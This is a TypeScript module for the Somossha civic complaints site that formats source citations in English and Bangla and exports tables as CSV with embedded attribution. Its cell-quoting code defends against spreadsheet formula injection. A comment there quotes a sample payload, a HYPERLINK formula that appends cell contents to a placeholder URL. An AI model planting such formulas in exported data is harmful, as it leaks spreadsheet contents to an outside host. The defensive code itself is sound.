import type { Lang } from './i18n'

/**
 * Citation and export: how a figure from this ledger travels, and how it carries
 * its source with it.
 *
 * WHY THIS EXISTS. The numbers on this site are only worth collecting if they
 * end up in an argument someone else is making: a journalist's paragraph, a
 * lawyer's annexure, a student's slide, an MP's question. Every one of those
 * uses needs two things this site was not giving them: the data in a form a
 * spreadsheet can open, and a sentence that says where it came from and when.
 * Without the second one the figure arrives unattributed, and an unattributed
 * figure about government misconduct is worth nothing to the person quoting it
 * and nothing to us.
 *
 * WHEN, NOT JUST WHERE. Every figure here is live: the same URL returns a bigger
 * number tomorrow. A citation without a retrieval date is therefore not a
 * citation, it is a link, and it cannot be checked by anyone reading the work it
 * appears in. The date is the point of the whole format.
 *
 * THE FORM IS A SENTENCE, not a bibliography style. Nobody in the intended
 * audience is writing APA, and a reader who needs APA can reshape a sentence
 * that carries every field. The Bangla form is written as Bangla rather than
 * translated from the English one.
 *
 * CSV, NOT JSON. The consumer is a person with a spreadsheet, not a program.
 */

export const SITE = 'https://somossha.me'

/** ISO date, no clock. A retrieval date is a date; the hour is false precision. */
export const today = (): string => new Date().toISOString().slice(0, 10)

export function citation(
  { title, url, lang, retrieved = today(), scope }:
  { title: string; url: string; lang: Lang; retrieved?: string
    /**
     * WHAT THE READER WAS ACTUALLY LOOKING AT. A figure on this site can be
     * narrowed on the page before it is quoted: districts rather than
     * divisions, one division rather than all eight, scored places only. A
     * citation that names only the chart cites a table the reader never saw,
     * and the person checking it lands on the default view and finds different
     * numbers. So the narrowing goes in the sentence, and the URL it is cited
     * at carries the same narrowing as query parameters.
     */
    scope?: string },
): string {
  const what = scope ? `"${title}" (${scope})` : `"${title}"`
  return lang === 'bn'
    ? `সমস্যা (somossha.me), ${what}, ${retrieved} তারিখে সংগৃহীত, ${url}`
    : `Somossha (somossha.me), ${what}, retrieved ${retrieved}, ${url}`
}

/** The absolute URL of a page, for a citation that has to survive being pasted. */
export const absolute = (path: string): string => `${SITE}${path.startsWith('/') ? path : `/${path}`}`

// ---------------------------------------------------------------------------

/**
 * RFC 4180 quoting. Everything is quoted rather than only the fields that need
 * it: a Bangla place name can contain a comma, an office name can contain a
 * quotation mark, and a rule with no exceptions is a rule that cannot be got
 * wrong later. Quotes double.
 */
const cell = (v: string | number | null | undefined): string => {
  const raw = String(v ?? '')
  // FORMULA INJECTION. Quoting satisfies the CSV grammar and does nothing about
  // this: Excel, LibreOffice and Sheets all evaluate a cell whose first
  // character is one of these, quoted or not. A complaint subject is free text
  // an anonymous stranger chose, so `=HYPERLINK("https://x/"&A1,"open")` in a
  // subject becomes a live exfiltration link the moment an operator opens the
  // export. A leading apostrophe is the one neutraliser every spreadsheet
  // agrees on, and it is stripped again by every CSV parser worth using.
  const safe = /^[=+\-@\t\r]/.test(raw) ? `'${raw}` : raw
  return `"${safe.replace(/"/g, '""')}"`
}

export type Table = { headers: string[]; rows: (string | number | null)[][] }

/**
 * A CSV that says where it came from, in comment lines above the header.
 *
 * THE ATTRIBUTION IS IN THE FILE, because the file is what gets forwarded. A
 * source line in the download page is lost the moment the CSV is attached to an
 * email. `#` comment lines are the convention every open-data portal uses for
 * this and the one every serious reader (pandas' `comment='#'`, R's `comment.char`)
 * already knows how to skip; a spreadsheet shows them as three text rows above
 * the table, which is ugly and correct rather than tidy and anonymous.
 *
 * CRLF because that is what RFC 4180 says and what Excel on Windows, the tool
 * this file will most often be opened in, is least surprised by. The BOM is for
 * the same reason and matters far more here than usually: without it, Excel
 * reads a UTF-8 CSV as Windows-1252 and every Bangla place name in the file
 * turns to mojibake, which for this dataset is most of the file.
 */
export function toCsv(
  table: Table,
  meta: { title: string; url: string; lang: Lang; retrieved?: string; scope?: string },
): string {
  const lines = [
    `# ${meta.title}`,
    `# ${citation({ ...meta, retrieved: meta.retrieved })}`,
    `# ${meta.lang === 'bn'
      ? 'এই তথ্য নাগরিকদের জমা দেওয়া অভিযোগ থেকে তৈরি এবং প্রতিনিয়ত বদলায়। ব্যবহার করলে সূত্র উল্লেখ করুন।'
      : 'Compiled from complaints filed by citizens; it changes continuously. Please cite the source if you use it.'}`,
    table.headers.map(cell).join(','),
    ...table.rows.map(r => r.map(cell).join(',')),
  ]
  return `﻿${lines.join('\r\n')}\r\n`
}

/** The filename a download lands under. Dated, so two exports never collide. */
export const csvName = (set: string, retrieved = today()): string =>
  `somossha-${set}-${retrieved}.csv`
